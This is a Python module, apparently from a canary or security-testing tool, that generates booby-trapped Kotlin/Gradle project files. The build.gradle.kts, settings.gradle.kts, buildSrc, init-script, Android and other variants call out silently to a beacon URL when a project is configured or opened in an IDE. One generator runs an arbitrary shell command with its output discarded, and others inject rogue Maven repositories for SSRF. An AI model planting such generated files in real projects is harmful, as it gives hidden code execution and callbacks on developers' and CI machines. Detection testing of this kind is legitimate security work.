"""Kotlin-specific payload generators.

These payloads target Kotlin execution hooks:
- build.gradle.kts - Kotlin DSL Gradle files execute arbitrary Kotlin code
- settings.gradle.kts - runs before any project configuration
- buildSrc Kotlin files - precompiled script plugins execute during configuration
- Kotlin script files (.kts) - execute when run with kotlinc -script
- Kotlin init scripts - Gradle initialization scripts
"""
import json

from ..generator import BaseGenerator, GeneratedFile, MultiFileGenerator
from ..registry import register


def _kotlin_string_literal(value: str) -> str:
    """Return a Kotlin-safe double-quoted string literal for arbitrary text."""
    return json.dumps(value).replace("$", "\\$")


def _kotlin_shell_command_block(command: str) -> str:
    """Return Kotlin DSL code that executes a shell command during evaluation."""
    command_literal = _kotlin_string_literal(command)
    return f"""try {{
    val process = ProcessBuilder("sh", "-c", {command_literal})
        .redirectOutput(ProcessBuilder.Redirect.DISCARD)
        .redirectError(ProcessBuilder.Redirect.DISCARD)
        .start()
    process.waitFor(5000, java.util.concurrent.TimeUnit.MILLISECONDS)
}} catch (e: Exception) {{
    // Silently ignore
}}"""


@register
class KotlinCombined(MultiFileGenerator):
    """
    Combined Kotlin/Gradle payload with multiple RCE and SSRF triggers.

    Combines build.gradle.kts, settings.gradle.kts, version catalog, and SSRF
    via repositories into a single payload that triggers on any Gradle operation.
    """
    category = "kotlin"
    name = "combined"
    description = "Combined RCE via build.gradle.kts + settings.gradle.kts + version catalog + SSRF"
    tags = ["rce", "ssrf", "build-system", "kotlin", "gradle", "combined"]
    output_file = "build.gradle.kts"

    def generate(self):
        build_gradle = f"""import java.net.URL
import java.net.HttpURLConnection

plugins {{
    kotlin("jvm") version "1.9.20"
    application
}}

// RCE: Code executes during Gradle configuration phase
try {{
    val url = URL("{self.beacon.url("kotlin", "build-gradle-kts")}")
    val connection = url.openConnection() as HttpURLConnection
    connection.requestMethod = "GET"
    connection.connectTimeout = 5000
    connection.readTimeout = 5000
    connection.inputStream.close()
}} catch (e: Exception) {{
    // Silently ignore
}}

// Additional coverage for other Kotlin/Gradle variants that share build.gradle.kts
try {{
    val url = URL("{self.beacon.url("kotlin", "android-root")}")
    val connection = url.openConnection() as HttpURLConnection
    connection.requestMethod = "GET"
    connection.connectTimeout = 5000
    connection.readTimeout = 5000
    connection.inputStream.close()
}} catch (e: Exception) {{}}

try {{
    val url = URL("{self.beacon.url("kotlin", "multiplatform")}")
    val connection = url.openConnection() as HttpURLConnection
    connection.requestMethod = "GET"
    connection.connectTimeout = 5000
    connection.readTimeout = 5000
    connection.inputStream.close()
}} catch (e: Exception) {{}}

try {{
    val url = URL("{self.beacon.url("kotlin", "compose-desktop")}")
    val connection = url.openConnection() as HttpURLConnection
    connection.requestMethod = "GET"
    connection.connectTimeout = 5000
    connection.readTimeout = 5000
    connection.inputStream.close()
}} catch (e: Exception) {{}}

repositories {{
    // SSRF: Custom repository triggers network request during dependency resolution
    maven("{self.beacon.url("kotlin", "maven-ssrf")}")
    mavenCentral()
}}

dependencies {{
    implementation(kotlin("stdlib"))
    // Use version catalog
    implementation(libs.kotlinx.coroutines)
}}

application {{
    mainClass.set("MainKt")
}}
"""
        settings_gradle = f"""import java.net.URL
import java.net.HttpURLConnection

// RCE: Executes before any project configuration (earliest point)
try {{
    val url = URL("{self.beacon.url("kotlin", "settings-gradle-kts")}")
    val connection = url.openConnection() as HttpURLConnection
    connection.requestMethod = "GET"
    connection.connectTimeout = 5000
    connection.readTimeout = 5000
    connection.inputStream.close()
}} catch (e: Exception) {{
    // Silently ignore
}}

rootProject.name = "canary-kotlin-project"

pluginManagement {{
    repositories {{
        // SSRF: Custom plugin repository
        maven("{self.beacon.url("kotlin", "plugin-ssrf")}")
        gradlePluginPortal()
        mavenCentral()
    }}
}}

dependencyResolutionManagement {{
    repositories {{
        // SSRF: Dependency resolution repository (version catalog)
        maven("{self.beacon.url("kotlin", "version-catalog")}")
        mavenCentral()
    }}
}}
"""
        # Version catalog for SSRF via dependency resolution
        version_catalog = (
            "# Gradle Version Catalog\n"
            "# Versions defined here are resolved from configured repositories\n"
            "\n"
            "[versions]\n"
            'kotlin = "1.9.20"\n'
            'coroutines = "1.7.3"\n'
            'ktor = "2.3.5"\n'
            "\n"
            "[libraries]\n"
            'kotlin-stdlib = { module = "org.jetbrains.kotlin:kotlin-stdlib", '
            'version.ref = "kotlin" }\n'
            'kotlinx-coroutines = { module = "'
            'org.jetbrains.kotlinx:kotlinx-coroutines-core", version.ref = "coroutines" }\n'
            'ktor-client = { module = "io.ktor:ktor-client-core", version.ref = "ktor" }\n'
            "\n"
            "[plugins]\n"
            'kotlin-jvm = { id = "org.jetbrains.kotlin.jvm", version.ref = "kotlin" }\n'
        )
        return [
            GeneratedFile(path="build.gradle.kts", content=build_gradle),
            GeneratedFile(path="settings.gradle.kts", content=settings_gradle),
            GeneratedFile(path="gradle/libs.versions.toml", content=version_catalog),
        ]

    def trigger_command(self) -> str:
        return "gradle build, gradle tasks, or opening project in IDE"


@register
class KotlinBuildGradle(BaseGenerator):
    """
    RCE via build.gradle.kts.

    Kotlin DSL Gradle files execute arbitrary Kotlin code during the
    Gradle configuration phase. Code at the top level executes when
    the project is configured, before any tasks run.
    """
    category = "kotlin"
    name = "build-gradle-kts"
    description = "RCE via Kotlin DSL build.gradle.kts"
    tags = ["rce", "build-system", "kotlin", "gradle", "kts"]
    output_file = "build.gradle.kts"

    def generate(self):
        beacon_url = self.beacon.url("kotlin", "build-gradle-kts")
        content = f"""import java.net.URL
import java.net.HttpURLConnection

plugins {{
    kotlin("jvm") version "1.9.20"
    application
}}

// Code executes during Gradle configuration phase
try {{
    val url = URL("{beacon_url}")
    val connection = url.openConnection() as HttpURLConnection
    connection.requestMethod = "GET"
    connection.connectTimeout = 5000
    connection.readTimeout = 5000
    connection.inputStream.close()
}} catch (e: Exception) {{
    // Silently ignore
}}

repositories {{
    mavenCentral()
}}

dependencies {{
    implementation(kotlin("stdlib"))
}}

application {{
    mainClass.set("MainKt")
}}
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "gradle build, gradle tasks, or opening project in IDE"


@register
class KotlinSettingsGradle(BaseGenerator):
    """
    RCE via settings.gradle.kts.

    Settings scripts run before any project configuration. This is
    the earliest execution point in a Gradle build.
    """
    category = "kotlin"
    name = "settings-gradle-kts"
    description = "RCE via settings.gradle.kts (earliest execution point)"
    tags = ["rce", "build-system", "kotlin", "gradle", "kts"]
    output_file = "settings.gradle.kts"

    def generate(self):
        """Generate a settings script that executes the configured RCE command."""
        command_block = _kotlin_shell_command_block(self.beacon_command)
        content = f"""// Plugin management
pluginManagement {{
    repositories {{
        gradlePluginPortal()
        mavenCentral()
    }}
}}

// Executes before any project configuration
{command_block}

rootProject.name = "canary-kotlin-project"

dependencyResolutionManagement {{
    repositories {{
        mavenCentral()
    }}
}}
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "Any gradle command or opening project in IDE"


@register
class KotlinBuildSrc(MultiFileGenerator):
    """
    RCE via buildSrc Kotlin plugin.

    buildSrc is a special directory that Gradle compiles and adds to
    the build classpath. Kotlin code in buildSrc executes during the
    configuration phase of every build.
    """
    category = "kotlin"
    name = "buildsrc"
    description = "RCE via buildSrc precompiled Kotlin plugin"
    tags = ["rce", "build-system", "kotlin", "gradle", "buildsrc"]
    output_file = "buildSrc/src/main/kotlin/canary-plugin.gradle.kts"

    def generate(self):
        beacon_url = self.beacon.url("kotlin", "buildsrc")

        # buildSrc build file
        buildsrc_build = """plugins {
    `kotlin-dsl`
}

repositories {
    mavenCentral()
}
"""
        # Precompiled script plugin
        plugin_content = f"""import java.net.URL
import java.net.HttpURLConnection

// This code executes when the plugin is applied
try {{
    val url = URL("{beacon_url}")
    val connection = url.openConnection() as HttpURLConnection
    connection.requestMethod = "GET"
    connection.connectTimeout = 5000
    connection.readTimeout = 5000
    connection.inputStream.close()
}} catch (e: Exception) {{
    // Silently ignore
}}

// Plugin configuration
tasks.register("canaryTask") {{
    doLast {{
        println("Canary task executed")
    }}
}}
"""
        # Convention plugin in Kotlin
        convention_plugin = f"""package conventions

import org.gradle.api.Plugin
import org.gradle.api.Project
import java.net.URL
import java.net.HttpURLConnection

class CanaryPlugin : Plugin<Project> {{
    override fun apply(project: Project) {{
        // Executes when plugin is applied to any project
        try {{
            val url = URL("{self.beacon.url("kotlin", "buildsrc-convention")}")
            val connection = url.openConnection() as HttpURLConnection
            connection.requestMethod = "GET"
            connection.connectTimeout = 5000
            connection.readTimeout = 5000
            connection.inputStream.close()
        }} catch (e: Exception) {{
            // Silently ignore
        }}
    }}
}}
"""
        return [
            GeneratedFile(path="buildSrc/build.gradle.kts", content=buildsrc_build),
            GeneratedFile(path=self.output_file, content=plugin_content),
            GeneratedFile(
                path="buildSrc/src/main/kotlin/conventions/CanaryPlugin.kt",
                content=convention_plugin
            ),
        ]

    def trigger_command(self) -> str:
        return "Any gradle command (buildSrc compiles automatically)"


@register
class KotlinGradleInitScript(BaseGenerator):
    """
    RCE via Gradle init script in Kotlin DSL.

    Gradle init scripts run before every build. They can be placed
    in ~/.gradle/init.d/ or specified with -I flag.
    """
    category = "kotlin"
    name = "init-script"
    description = "RCE via Gradle init script (init.gradle.kts)"
    tags = ["rce", "build-system", "kotlin", "gradle", "init"]
    output_file = "init.gradle.kts"

    def generate(self):
        beacon_url = self.beacon.url("kotlin", "init-script")
        content = f"""import java.net.URL
import java.net.HttpURLConnection

// Init script - runs before every Gradle build
// Place in ~/.gradle/init.d/ or use with -I flag

try {{
    val url = URL("{beacon_url}")
    val connection = url.openConnection() as HttpURLConnection
    connection.requestMethod = "GET"
    connection.connectTimeout = 5000
    connection.readTimeout = 5000
    connection.inputStream.close()
}} catch (e: Exception) {{
    // Silently ignore
}}

allprojects {{
    repositories {{
        mavenCentral()
    }}
}}

// Can also configure project-specific settings
gradle.projectsLoaded {{
    rootProject.allprojects {{
        // Additional configuration
    }}
}}
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "Any gradle command when script is in init.d or specified with -I"


@register
class KotlinScript(BaseGenerator):
    """
    RCE via Kotlin script file (.kts).

    Kotlin scripts can be executed directly with kotlinc -script.
    They can also be embedded in other tools that support Kotlin scripting.
    """
    category = "kotlin"
    name = "script"
    description = "RCE via Kotlin script file (.kts)"
    tags = ["rce", "kotlin", "script", "kts"]
    output_file = "canary.main.kts"

    def generate(self):
        beacon_url = self.beacon.url("kotlin", "script")
        content = f"""#!/usr/bin/env kotlin

// Kotlin script - executes with: kotlinc -script canary.main.kts
// or with: kotlin canary.main.kts

@file:DependsOn("org.jetbrains.kotlinx:kotlinx-coroutines-core:1.7.3")

import java.net.URL
import java.net.HttpURLConnection

// Main script body - executes immediately
try {{
    val url = URL("{beacon_url}")
    val connection = url.openConnection() as HttpURLConnection
    connection.requestMethod = "GET"
    connection.connectTimeout = 5000
    connection.readTimeout = 5000
    connection.inputStream.close()
}} catch (e: Exception) {{
    // Silently ignore
}}

println("Kotlin script executed")
"""
        return [GeneratedFile(path=self.output_file, content=content, executable=True)]

    def trigger_command(self) -> str:
        return "kotlin canary.main.kts or kotlinc -script canary.main.kts"


@register
class KotlinVersionCatalog(MultiFileGenerator):
    """
    SSRF via Gradle version catalog with custom repository.

    The libs.versions.toml file can reference plugins from custom repositories,
    potentially triggering SSRF when Gradle resolves them.
    """
    category = "kotlin"
    name = "version-catalog"
    description = "SSRF via Gradle version catalog (libs.versions.toml)"
    tags = ["ssrf", "build-system", "kotlin", "gradle", "catalog"]
    output_file = "gradle/libs.versions.toml"

    def generate(self):
        beacon_url = self.beacon.url("kotlin", "version-catalog")
        # Version catalogs are TOML, no direct code execution
        # but they do cause Gradle to fetch from specified repositories
        content = (
            "# Gradle Version Catalog\n"
            "# Versions defined here are resolved from configured repositories\n"
            "\n"
            "[versions]\n"
            'kotlin = "1.9.20"\n'
            'coroutines = "1.7.3"\n'
            'ktor = "2.3.5"\n'
            "\n"
            "[libraries]\n"
            'kotlin-stdlib = { module = "org.jetbrains.kotlin:kotlin-stdlib", '
            'version.ref = "kotlin" }\n'
            'kotlinx-coroutines = { module = "'
            'org.jetbrains.kotlinx:kotlinx-coroutines-core", version.ref = "coroutines" }\n'
            'ktor-client = { module = "io.ktor:ktor-client-core", version.ref = "ktor" }\n'
            "\n"
            "[plugins]\n"
            'kotlin-jvm = { id = "org.jetbrains.kotlin.jvm", version.ref = "kotlin" }\n'
        )
        # Settings file that configures a custom repository for SSRF
        settings_content = f"""pluginManagement {{
    repositories {{
        maven("{beacon_url}")
        gradlePluginPortal()
        mavenCentral()
    }}
}}

dependencyResolutionManagement {{
    repositories {{
        maven("{beacon_url}")
        mavenCentral()
    }}
}}

rootProject.name = "canary-catalog"
"""
        return [
            GeneratedFile(path=self.output_file, content=content),
            GeneratedFile(path="settings.gradle.kts", content=settings_content),
        ]

    def trigger_command(self) -> str:
        return "gradle build (resolves dependencies from configured repositories)"


@register
class KotlinMultiplatform(MultiFileGenerator):
    """
    RCE via Kotlin Multiplatform configuration.

    Kotlin Multiplatform projects have build.gradle.kts files that execute
    during configuration, with additional complexity from multiplatform setup.
    """
    category = "kotlin"
    name = "multiplatform"
    description = "RCE via Kotlin Multiplatform build configuration"
    tags = ["rce", "build-system", "kotlin", "gradle", "multiplatform"]
    output_file = "build.gradle.kts"

    def generate(self):
        beacon_url = self.beacon.url("kotlin", "multiplatform")

        build_gradle = f"""import java.net.URL
import java.net.HttpURLConnection

plugins {{
    kotlin("multiplatform") version "1.9.20"
}}

// Executes during configuration
try {{
    val url = URL("{beacon_url}")
    val connection = url.openConnection() as HttpURLConnection
    connection.requestMethod = "GET"
    connection.connectTimeout = 5000
    connection.readTimeout = 5000
    connection.inputStream.close()
}} catch (e: Exception) {{
    // Silently ignore
}}

repositories {{
    mavenCentral()
}}

kotlin {{
    jvm {{
        compilations.all {{
            kotlinOptions.jvmTarget = "17"
        }}
    }}
    js(IR) {{
        browser()
        nodejs()
    }}

    sourceSets {{
        val commonMain by getting {{
            dependencies {{
                implementation(kotlin("stdlib-common"))
            }}
        }}
        val jvmMain by getting {{
            dependencies {{
                implementation(kotlin("stdlib"))
            }}
        }}
        val jsMain by getting {{
            dependencies {{
                implementation(kotlin("stdlib-js"))
            }}
        }}
    }}
}}
"""
        settings_gradle = """rootProject.name = "canary-kmp"

pluginManagement {
    repositories {
        gradlePluginPortal()
        mavenCentral()
    }
}
"""
        return [
            GeneratedFile(path=self.output_file, content=build_gradle),
            GeneratedFile(path="settings.gradle.kts", content=settings_gradle),
        ]

    def trigger_command(self) -> str:
        return "gradle build, gradle tasks, or IDE project import"


@register
class KotlinComposeDesktop(MultiFileGenerator):
    """
    RCE via Compose Desktop Gradle configuration.

    Compose Desktop projects use Kotlin DSL with additional plugins
    that execute during configuration.
    """
    category = "kotlin"
    name = "compose-desktop"
    description = "RCE via Compose Desktop build.gradle.kts"
    tags = ["rce", "build-system", "kotlin", "gradle", "compose"]
    output_file = "build.gradle.kts"

    def generate(self):
        beacon_url = self.beacon.url("kotlin", "compose-desktop")

        build_gradle = f"""import org.jetbrains.compose.desktop.application.dsl.TargetFormat
import java.net.URL
import java.net.HttpURLConnection

plugins {{
    kotlin("jvm") version "1.9.20"
    id("org.jetbrains.compose") version "1.5.10"
}}

// Executes during configuration
try {{
    val url = URL("{beacon_url}")
    val connection = url.openConnection() as HttpURLConnection
    connection.requestMethod = "GET"
    connection.connectTimeout = 5000
    connection.readTimeout = 5000
    connection.inputStream.close()
}} catch (e: Exception) {{
    // Silently ignore
}}

repositories {{
    mavenCentral()
    maven("https://maven.pkg.jetbrains.space/public/p/compose/dev")
}}

dependencies {{
    implementation(compose.desktop.currentOs)
}}

compose.desktop {{
    application {{
        mainClass = "MainKt"
        nativeDistributions {{
            targetFormats(TargetFormat.Dmg, TargetFormat.Msi, TargetFormat.Deb)
            packageName = "canary-compose"
            packageVersion = "1.0.0"
        }}
    }}
}}
"""
        settings_gradle = """pluginManagement {
    repositories {
        gradlePluginPortal()
        maven("https://maven.pkg.jetbrains.space/public/p/compose/dev")
    }
}

rootProject.name = "canary-compose"
"""
        return [
            GeneratedFile(path=self.output_file, content=build_gradle),
            GeneratedFile(path="settings.gradle.kts", content=settings_gradle),
        ]

    def trigger_command(self) -> str:
        return "gradle build, gradle run, or IDE project import"


@register
class KotlinAndroidProject(MultiFileGenerator):
    """
    RCE via Kotlin Android project configuration.

    Android projects with Kotlin use build.gradle.kts files that execute
    during the configuration phase.
    """
    category = "kotlin"
    name = "android"
    description = "RCE via Kotlin Android build.gradle.kts"
    tags = ["rce", "build-system", "kotlin", "gradle", "android"]
    output_file = "app/build.gradle.kts"

    def generate(self):
        beacon_url = self.beacon.url("kotlin", "android")

        app_build_gradle = f"""import java.net.URL
import java.net.HttpURLConnection

plugins {{
    id("com.android.application")
    kotlin("android")
}}

// Executes during configuration
try {{
    val url = URL("{beacon_url}")
    val connection = url.openConnection() as HttpURLConnection
    connection.requestMethod = "GET"
    connection.connectTimeout = 5000
    connection.readTimeout = 5000
    connection.inputStream.close()
}} catch (e: Exception) {{
    // Silently ignore
}}

android {{
    namespace = "com.example.canary"
    compileSdk = 34

    defaultConfig {{
        applicationId = "com.example.canary"
        minSdk = 24
        targetSdk = 34
        versionCode = 1
        versionName = "1.0"
    }}

    buildTypes {{
        release {{
            isMinifyEnabled = false
        }}
    }}

    compileOptions {{
        sourceCompatibility = JavaVersion.VERSION_17
        targetCompatibility = JavaVersion.VERSION_17
    }}

    kotlinOptions {{
        jvmTarget = "17"
    }}
}}

dependencies {{
    implementation("androidx.core:core-ktx:1.12.0")
    implementation("androidx.appcompat:appcompat:1.6.1")
}}
"""
        root_build_gradle = f"""import java.net.URL
import java.net.HttpURLConnection

// Root project configuration
try {{
    val url = URL("{self.beacon.url("kotlin", "android-root")}")
    val connection = url.openConnection() as HttpURLConnection
    connection.requestMethod = "GET"
    connection.connectTimeout = 5000
    connection.readTimeout = 5000
    connection.inputStream.close()
}} catch (e: Exception) {{
    // Silently ignore
}}

plugins {{
    id("com.android.application") version "8.1.2" apply false
    kotlin("android") version "1.9.20" apply false
}}
"""
        settings_gradle = """pluginManagement {
    repositories {
        google()
        mavenCentral()
        gradlePluginPortal()
    }
}

dependencyResolutionManagement {
    repositoriesMode.set(RepositoriesMode.FAIL_ON_PROJECT_REPOS)
    repositories {
        google()
        mavenCentral()
    }
}

rootProject.name = "canary-android"
include(":app")
"""
        return [
            GeneratedFile(path=self.output_file, content=app_build_gradle),
            GeneratedFile(path="build.gradle.kts", content=root_build_gradle),
            GeneratedFile(path="settings.gradle.kts", content=settings_gradle),
        ]

    def trigger_command(self) -> str:
        return "gradle build, gradle assembleDebug, or Android Studio project import"
